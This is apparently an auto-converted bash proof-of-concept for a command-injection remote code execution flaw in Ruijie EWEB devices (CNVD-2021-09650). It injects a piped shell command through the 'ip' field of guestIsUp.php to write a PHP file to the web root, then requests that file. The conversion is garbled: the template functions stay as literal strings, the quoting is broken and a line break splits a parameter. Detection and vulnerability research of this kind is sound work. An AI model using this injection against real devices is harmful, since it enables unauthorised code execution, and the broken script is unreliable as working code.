#!/bin/bash
# Converted from pocs\ruijie-eweb-rce-cnvd-2021-09650.yml

r1="randomLowercase(4)"
r2="randomLowercase(4)"
phpcode=""<?php echo '" + r1 + "'; unlink(__FILE__); ?>"
"
payload="base64(phpcode)"

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/guest_auth/guestIsUp.php" "ip=127.0.0.1|echo '$payload' | base64 -d > $r2.php&mac=00-00
"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/guest_auth/$r2.php"
